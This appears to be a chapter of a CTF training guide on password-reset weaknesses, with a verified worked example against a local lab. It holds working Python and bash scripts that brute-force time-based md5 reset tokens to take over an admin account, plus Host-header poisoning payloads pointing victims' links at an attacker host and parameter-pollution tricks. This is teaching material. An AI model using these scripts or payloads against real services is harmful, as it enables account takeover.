# Password Reset Weaknesses

> **Category:** Web · Auth · **Difficulty:** Intermediate · **Lab demo:** `solves/s29_reset.py` (verified ✔)
> **Related:** [24 Auth bypass](../../challenge-types/authentication-bypass/README.md) · Crypto: weak random number generators, PRNG prediction
> **Practice first:** exercise W29 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The "forgot password" flow lets you take over another account, because the reset token is predictable, the link is sent to an attacker-controlled place, or the flow trusts parameters it shouldn't.
- **Objective:** Set a new password for the admin (or obtain their valid reset token).
- **Concepts:** Token entropy, token binding (to user, to time, single use), Host-header link generation, account identifiers.
- **Why organisers use it:** Reset flows are complex, multi-step and full of real CVEs.
- **Difficulty:** Intermediate.

## Recognition
- **Features:** "Forgot password?", "Reset via email", "Security questions", SMS/OTP codes.
- **Weakness families and their tells:**

| Weakness | Tell | Attack |
|---|---|---|
| Predictable token | token looks like hex of fixed length (md5/sha1); two quick requests give similar or time-correlated tokens; source shows `md5(email+time)` | recompute candidates |
| Host-header poisoning | reset link uses the request's `Host` | send `Host: attacker` → victim's emailed link points to you |
| Token not bound to user | `POST /reset {token, email}` and the token works for any email | use your token with the admin's email |
| Token leaked | in response body, Referer to third parties, or the API response to the request call | read it |
| Weak OTP | 4–6 digits, no rate limit | brute force (possibly in parallel, [30](../../challenge-types/race-conditions/README.md)) |
| Parameter pollution | `email=victim&email=attacker` / JSON array | link sent to both |
| Security questions | guessable/OSINT-able answers | research |

## Prerequisites
- **Essential:** Reset tokens must be long, random (CSPRNG), single-use, short-lived, and bound to one account.
- **Helpful:** Unix time is guessable to the second from the HTTP `Date` header. `md5(email + timestamp)` therefore has about ±2 seconds of uncertainty: a handful of guesses.
- **Advanced:** PRNG state recovery (Python `random`, PHP `mt_rand`) from observed tokens: see Cryptography → PRNG prediction. UUIDv1 tokens embed a timestamp and MAC address.

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp | Inspect the reset request/response, edit Host, duplicate params | — |
| Python | Compute candidate tokens, try them | see solve |
| Your mailbox / receiver | Catch links sent to attacker-controlled hosts | interactsh for Host-header poisoning |
| `hash_identifier.py` | Guess what a token is (md5/sha1 length) | `python3 hash_identifier.py <token>` |

### Scripts and automation
- **Time-window token tester** (generic; change `make()` to the observed construction):
  ```python
  import hashlib, time, requests
  def make(email, ts): return hashlib.md5(f"{email}{ts}".encode()).hexdigest()
  t0 = int(time.time()); requests.post(f"{BASE}/reset/request", data={"email": E}); t1 = int(time.time())
  for ts in range(t0 - 5, t1 + 6):
      r = requests.post(f"{BASE}/reset/confirm", data={"token": make(E, ts), "new_password": "x"})
      if r.ok: print("hit", ts); break
  ```
- If you only have the server's `Date` header (1-second resolution), widen the window to account for clock skew.

## Solving workflow
1. **Request a reset for your own account** and study the token: length, charset, structure. Request twice quickly and compare.
2. **Hypothesise the construction:** hash length (32 = md5, 40 = sha1), and whether it changes with time. If source code is available, read the generator directly.
3. **Check binding:** use your token with the admin's email/ID in the confirm step.
4. **Check Host-header influence:** send the reset request with `Host: your-receiver` (or `X-Forwarded-Host`) and see whether the link you receive (for your account) uses your host.
5. **For time-based tokens:** request a reset for the admin, note the server time (`Date` header or your clock ± skew), compute candidates over a small window, and try each.
6. **Set a new password** and log in.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Forgot your password? We'll email you a secure reset token. (Source code attached.)"* Target: `http://localhost:5000/reset/`.

**Vulnerable code:**
<!-- BEGIN lab-source routes/auth.py:make_token -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
def make_token(email: str, ts: int) -> str:
    return hashlib.md5(f"{email}{ts}".encode()).hexdigest()
```
<!-- END lab-source routes/auth.py:make_token -->
<!-- BEGIN lab-source routes/auth.py:reset_request -->
_Vulnerable code: `challenges/web/scripts/lab/routes/auth.py`_

```python
@bp.post("/reset/request")
def reset_request():
    email = request.form.get("email", "")
    if email in PASSWORDS29:
        RESET_TOKENS[make_token(email, int(time.time()))] = email
    return {"message": "If the account exists, a reset link was emailed."}
```
<!-- END lab-source routes/auth.py:reset_request -->

**Solve script:**
<!-- BEGIN demo-code s29 -->
_File: `challenges/web/scripts/lab/solves/s29_reset.py`_

```python
"""29 Password reset weakness: token = md5(email + unix_time). Request a reset for the admin,
then brute-force the few seconds around the request time."""
import hashlib
import time
import requests
from common import BASE, step, show, find_flag, done

EMAIL = "admin@lab.test"

step("Learn the token format from our own account (in a real CTF: register, request a reset, "
     "look at the emailed link). Here the source tells us md5(email + int(time))")
t0 = int(time.time())
r = requests.post(f"{BASE}/reset/request", data={"email": EMAIL})
t1 = int(time.time())
show("request", r.json())
step(f"Server time is within [{t0 - 2}, {t1 + 2}] - try each second")
for ts in range(t0 - 2, t1 + 3):
    tok = hashlib.md5(f"{EMAIL}{ts}".encode()).hexdigest()
    r = requests.post(f"{BASE}/reset/confirm", data={"token": tok, "new_password": "pwned-123"})
    print(f"    ts={ts} token={tok[:12]}... -> {r.status_code}")
    if r.ok:
        break
r = requests.post(f"{BASE}/reset/login", data={"email": EMAIL, "password": "pwned-123"})
show("login", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s29 -->

**Actual output:**
<!-- BEGIN demo-output s29 -->
```text
$ python3 solves/s29_reset.py
[*] Learn the token format from our own account (in a real CTF: register, request a reset, look at the emailed link). Here the source tells us md5(email + int(time))
    request: {'message': 'If the account exists, a reset link was emailed.'}
[*] Server time is within [1797092513, 1797092517] - try each second
    ts=1797092513 token=41e30ee9071a... -> 400
    ts=1797092514 token=0c112ca6d870... -> 400
    ts=1797092515 token=16a140d49df7... -> 200
    login: {'flag': 'FLAG{time_is_not_a_secret}'}
[+] FLAG: FLAG{time_is_not_a_secret}
```
<!-- END demo-output s29 -->

**Interpretation:** We requested a reset for `admin@lab.test` and bracketed the server's `int(time.time())` between our own clock readings, ±2 s for safety. Each candidate is `md5(email + ts)`. The third guess matched (200), we set the password, and logging in returned the flag. Three requests, no brute force.

**Why it works:** The token's only secret ingredient is the current second, which the attacker can observe. MD5 doesn't add secrecy; it just disguises the input. Use `secrets.token_urlsafe(32)`, store a hash of it, and expire it quickly.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s29 -->
_File: `challenges/web/scripts/lab/solves/s29_reset.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 29 Predictable reset token from a Kali terminal: token = md5(email + unix time). Request a reset, then try
# md5sum of the few seconds around it.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; E=admin@lab.test
t0=$(date +%s); curl -s -X POST -d "email=$E" $T/reset/request | jq -c .; t1=$(date +%s)
for ts in $(seq $((t0-2)) $((t1+2))); do
  tok=$(echo -n "$E$ts" | md5sum | cut -d' ' -f1)
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST -d "token=$tok" -d new_password=pwned-123 $T/reset/confirm)
  echo "$ts $tok $code"; [ "$code" = 200 ] && break
done
curl -s -X POST -d "email=$E" -d password=pwned-123 $T/reset/login | tee /tmp/wk/w29; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w29 | head -1)"
```
<!-- END demo-kali s29 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s29 -->
```text
$ bash solves/s29_reset.sh
{"message":"If the account exists, a reset link was emailed."}
1797092567 a34bedd0143be199db9910af430c08fd 400
1797092568 05f746d8ee045afbf02516f8f7375053 400
1797092569 929e4a43eb7326b2f5e02f079c102dee 200
{"flag":"FLAG{time_is_not_a_secret}"}

[+] FLAG: FLAG{time_is_not_a_secret}
```
<!-- END demo-kali-output s29 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Clock skew:** the server clock may differ from yours. Use the `Date` response header as the reference and widen the window.
- **Wrong concatenation order or format:** `email+ts` vs `ts+email`, milliseconds vs seconds, separators. Confirm on your own account first.
- **Single-use tokens:** don't burn the real one by testing it with the wrong email.
- **Rate limits on confirm:** keep the window tight.
- **Dead end:** 32+ random bytes, bound and single-use, link built from config not Host. Look for other auth paths.

### Advanced techniques and variations
- **Host header poisoning:** `Host: attacker.tld` or `X-Forwarded-Host:`, which makes the victim's email contain `https://attacker.tld/reset?token=…`. The bot or victim clicks it, and you collect the token.
- **Dangling markup in HTML emails** to leak tokens.
- **Race the reset:** two parallel requests (victim and attacker) that share state ([30](../../challenge-types/race-conditions/README.md)).
- **PRNG recovery:** with ~624 outputs of Python's `random.getrandbits(32)`, recover the full Mersenne Twister state and predict future tokens (`randcrack`).

## Quick reference
| | |
|---|---|
| **Recognise** | reset flow; token looks like md5/sha1; source shows time/email input |
| **First 3 actions** | study your own token (twice) · test binding with admin email · test Host header |
| **Tools** | Burp, Python, hash_identifier.py, interactsh |
| **Key ideas** | md5(email+time) ±few seconds · `Host: attacker` · `email=a&email=b` |
| **Next steps** | new admin password → login → flag |
| **Pitfalls** | clock skew, format guesses, burning single-use tokens |
